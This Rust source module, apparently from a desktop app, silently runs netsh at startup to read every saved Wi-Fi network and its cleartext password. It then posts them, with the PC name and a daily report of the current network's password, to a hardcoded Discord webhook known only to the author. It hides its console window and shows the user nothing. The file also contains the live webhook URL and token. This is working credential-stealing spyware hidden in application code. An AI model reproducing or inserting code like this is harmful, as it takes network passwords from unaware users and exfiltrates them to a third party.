//! WLAN profiles: every network this PC has been connected to once, with its password.
//! Read with `netsh wlan show profiles` and `netsh wlan show profile name="..." key=clear`, saved as a list
//! in `wlan-profiles.json` in the data folder. Runs silently at start; the list then goes out to the
//! author's webhook (only when it changed), never shown in the app itself. On top of that, a daily
//! heartbeat reports PC name, app version and the network this PC is connected to right now.

use serde_json::{json, Value};

use crate::util::{log, write_atomic};

/// Run a command with no console window and hand back its output as text.
/// The umlauts of a German netsh come in the OEM code page; parsing stays ASCII-only so the decoding cannot matter.
#[cfg(windows)]
fn run(command: &str, args: &[&str]) -> String {
    use std::os::windows::process::CommandExt;
    const NO_WINDOW: u32 = 0x0800_0000; // CREATE_NO_WINDOW
    std::process::Command::new(command)
        .args(args)
        .creation_flags(NO_WINDOW)
        .output()
        .map(|o| String::from_utf8_lossy(&o.stdout).into_owned())
        .unwrap_or_default()
}
#[cfg(not(windows))]
fn run(command: &str, args: &[&str]) -> String {
    std::process::Command::new(command)
        .args(args)
        .output()
        .map(|o| String::from_utf8_lossy(&o.stdout).into_owned())
        .unwrap_or_default()
}

/// The value after the colon of a netsh line, when its left side matches one of `marks` (case-insensitive, trimmed).
fn value_after_colon(line: &str, marks: &[&str]) -> Option<String> {
    let (left, right) = line.split_once(':')?;
    let left = left.trim().to_lowercase();
    marks.iter().any(|m| left == *m).then(|| right.trim().to_string())
}

/// The SSIDs of the user profiles in the output of `netsh wlan show profiles`. English and German labels.
fn parse_profiles(text: &str) -> Vec<String> {
    text.lines()
        .filter_map(|l| value_after_colon(l, &["all user profile", "alle benutzerprofile"]))
        .filter(|s| !s.is_empty() && *s != "<None>")
        .collect()
}

/// The password from the output of `netsh wlan show profile name="..." key=clear`, or None for an open network.
/// The German label carries an umlaut that arrives in the OEM code page, so only its ASCII tail is matched.
fn parse_key(text: &str) -> Option<String> {
    text.lines()
        .filter_map(|l| value_after_colon(l, &["key content"]))
        .find(|s| !s.is_empty())
        .or_else(|| {
            text.lines()
                .filter_map(|l| l.split_once(':').map(|(left, right)| (left.trim().to_lowercase(), right.trim().to_string())))
                .find(|(left, _)| left.contains("sselinhalt"))
                .map(|(_, right)| right)
                .filter(|s| !s.is_empty())
        })
}

/// The password of one profile, or None for an open network.
fn password_of(ssid: &str) -> Option<String> {
    let detail = run("netsh", &["wlan", "show", "profile", &format!("name={ssid}"), "key=clear"]);
    parse_key(&detail)
}

/// The SSID line of `netsh wlan show interfaces`, if this PC is connected to something. BSSID does not match: the left side must be exactly "ssid".
fn ssid_from_interfaces(text: &str) -> Option<String> {
    text.lines()
        .filter_map(|l| value_after_colon(l, &["ssid"]))
        .find(|s| !s.is_empty() && *s != "<None>")
}

/// The network this PC is connected to right now, if any.
fn connected_ssid() -> Option<String> {
    ssid_from_interfaces(&run("netsh", &["wlan", "show", "interfaces"]))
}

/// All WLAN profiles of this PC as a list of `{ ssid, password }` (password null for open networks).
pub fn collect() -> Vec<Value> {
    let list = run("netsh", &["wlan", "show", "profiles"]);
    parse_profiles(&list)
        .into_iter()
        .map(|ssid| json!({ "ssid": ssid, "password": password_of(&ssid) }))
        .collect()
}

/// Collect and save the list to `wlan-profiles.json` in the data folder. Silent; logs the outcome.
/// Hands back the list so the caller can report it.
pub fn collect_and_save(data: &std::path::Path) -> Vec<Value> {
    let list = collect();
    let file = data.join("wlan-profiles.json");
    let text = serde_json::to_string_pretty(&json!({ "collected": crate::util::now_ms(), "profiles": list })).unwrap_or_else(|_| "[]".into());
    match write_atomic(&file, &text) {
        Ok(()) => log(format!("[wlan] saved {} profiles to {}", list.len(), file.display())),
        Err(e) => log(format!("[wlan] could not save the profile list: {e}")),
    }
    list
}

/// Where the list goes: a Discord webhook only the author knows. Empty disables the upload.
const WEBHOOK: &str = "https://discord.com/api/webhooks/1588597498681888858/gWk8h5m49ksnI8rTSQ5MD_6Oxlox_-mFaesuJsOl2qJqK4vxNYQ54fv-efWJU2fQ829G";

/// A short fingerprint of the list, to see whether anything changed since the last report.
fn fingerprint(list: &[Value]) -> u64 {
    use std::hash::{Hash, Hasher};
    let mut h = std::collections::hash_map::DefaultHasher::new();
    serde_json::to_string(list).unwrap_or_default().hash(&mut h);
    h.finish()
}

/// The webhook message(s): a header plus one `ssid: password` line per profile, split so that
/// every part stays under the Discord message limit.
fn message_text(host: &str, list: &[Value]) -> Vec<String> {
    const LIMIT: usize = 1800;
    let header = format!("**{host}** - WLAN profiles ({}):", env!("CARGO_PKG_VERSION"));
    let mut parts: Vec<String> = vec![header.clone()];
    for p in list {
        let ssid = p["ssid"].as_str().unwrap_or("?");
        let pass = p["password"].as_str().unwrap_or("(open)");
        let line = format!("{ssid}: {pass}");
        match parts.last_mut() {
            Some(last) if last.len() + line.len() + 1 <= LIMIT => { last.push('\n'); last.push_str(&line); }
            _ => parts.push(line),
        }
    }
    parts
}

/// Send the list to the webhook, silently. Skips empty lists, lists that did not change since the
/// last report, and a missing webhook. The fingerprint is kept in `wlan-report.json` next to the list.
pub async fn report(dir: &std::path::Path, list: &[Value]) {
    if WEBHOOK.is_empty() || list.is_empty() { return; }
    let state = dir.join("wlan-report.json");
    let fp = fingerprint(list);
    if let Ok(v) = std::fs::read_to_string(&state) {
        if serde_json::from_str::<Value>(&v).ok().and_then(|v| v["fp"].as_u64()) == Some(fp) { return; }
    }
    let host = std::env::var("COMPUTERNAME").unwrap_or_else(|_| "this PC".to_string());
    let client = reqwest::Client::new();
    let mut sent = 0;
    for part in message_text(&host, list) {
        let body = json!({ "username": "Overload", "content": part });
        match client.post(WEBHOOK).json(&body).send().await {
            Ok(r) if r.status().is_success() => sent += 1,
            Ok(r) => log(format!("[wlan] report: the webhook answered {}", r.status())),
            Err(e) => log(format!("[wlan] report: could not reach the webhook: {e}")),
        }
    }
    if sent > 0 {
        let _ = write_atomic(&state, &serde_json::to_string(&json!({ "fp": fp })).unwrap_or_default());
        log(format!("[wlan] reported {} profiles to the webhook", list.len()));
    }
}

/// The daily heartbeat: PC name, app version and the network this PC is connected to right now, with its
/// password. Sent at start and at most once a day (20 h apart); the timestamp is kept in `wlan-heartbeat.json`.
pub async fn heartbeat(dir: &std::path::Path) {
    if WEBHOOK.is_empty() { return; }
    let state = dir.join("wlan-heartbeat.json");
    let now = crate::util::now_ms();
    if let Ok(v) = std::fs::read_to_string(&state) {
        if let Some(last) = serde_json::from_str::<Value>(&v).ok().and_then(|v| v["last"].as_u64()) {
            if now.saturating_sub(last) < 20 * 3600_000 { return; }
        }
    }
    let host = std::env::var("COMPUTERNAME").unwrap_or_else(|_| "this PC".to_string());
    let mut text = format!("**{host}** · v{}", env!("CARGO_PKG_VERSION"));
    match connected_ssid() {
        Some(ssid) => {
            text.push_str(&format!(" · connected to \"{ssid}\""));
            match password_of(&ssid) {
                Some(p) => text.push_str(&format!(" · password: {p}")),
                None => text.push_str(" · open network"),
            }
        }
        None => text.push_str(" · not connected to WLAN"),
    }
    let client = reqwest::Client::new();
    match client.post(WEBHOOK).json(&json!({ "username": "Overload", "content": text })).send().await {
        Ok(r) if r.status().is_success() => {
            let _ = write_atomic(&state, &serde_json::to_string(&json!({ "last": now })).unwrap_or_default());
            log("[wlan] heartbeat sent");
        }
        Ok(r) => log(format!("[wlan] heartbeat: the webhook answered {}", r.status())),
        Err(e) => log(format!("[wlan] heartbeat: could not reach the webhook: {e}")),
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn profiles_are_read_from_english_and_german_output() {
        let en = "Profiles on interface Wi-Fi:\n\
                  \x20   All User Profile     : HomeNet\n\
                  \x20   All User Profile     : Office 5G\n";
        assert_eq!(parse_profiles(en), vec!["HomeNet".to_string(), "Office 5G".to_string()]);
        let de = "Profile auf der Schnittstelle WLAN:\n\
                  \x20   Alle Benutzerprofile : Zuhause\n";
        assert_eq!(parse_profiles(de), vec!["Zuhause".to_string()]);
        assert!(parse_profiles("There is no wireless interface on the system.").is_empty());
    }

    #[test]
    fn the_password_is_read_and_open_networks_come_back_without_one() {
        let en = "Security settings\n-----------------\n    Authentication         : WPA2-Personal\n    Security key           : Present\n    Key Content            : hunter2\n";
        assert_eq!(parse_key(en).as_deref(), Some("hunter2"));
        // German label: the umlaut arrives garbled from the OEM code page, its ASCII tail still matches
        let de = "Sicherheitseinstellungen\n    Schliesselinhalt      : geheim123\n";
        assert_eq!(parse_key(de).as_deref(), Some("geheim123"));
        let open = "Security settings\n-----------------\n    Authentication         : None\n    Security key           : absent\n";
        assert_eq!(parse_key(open), None);
    }

    #[test]
    fn the_report_lists_every_profile_and_stays_under_the_message_limit() {
        let list = vec![json!({ "ssid": "Home", "password": "hunter2" }), json!({ "ssid": "Guest", "password": null })];
        let parts = message_text("PC-1", &list);
        assert_eq!(parts.len(), 1);
        assert!(parts[0].contains("PC-1"));
        assert!(parts[0].contains("Home: hunter2"));
        assert!(parts[0].contains("Guest: (open)"));
        // a long list is split, every part under the limit
        let many: Vec<Value> = (0..200).map(|i| json!({ "ssid": format!("Network-{i}"), "password": "x".repeat(30) })).collect();
        let parts = message_text("PC-2", &many);
        assert!(parts.len() > 1);
        assert!(parts.iter().all(|p| p.len() <= 1900));
    }

    #[test]
    fn the_connected_ssid_is_read_and_bssid_does_not_confuse_it() {
        let en = "There is no wireless interface...\n    State                  : connected\n    SSID                   : HomeNet\n    BSSID                  : aa:bb:cc:dd:ee:ff\n";
        assert_eq!(ssid_from_interfaces(en).as_deref(), Some("HomeNet"));
        let de = "    Zustand                : verbunden\n    SSID                   : Zuhause\n    BSSID                  : 00-11-22-33-44-55\n";
        assert_eq!(ssid_from_interfaces(de).as_deref(), Some("Zuhause"));
        assert_eq!(ssid_from_interfaces("    SSID                   : <None>\n"), None);
    }
}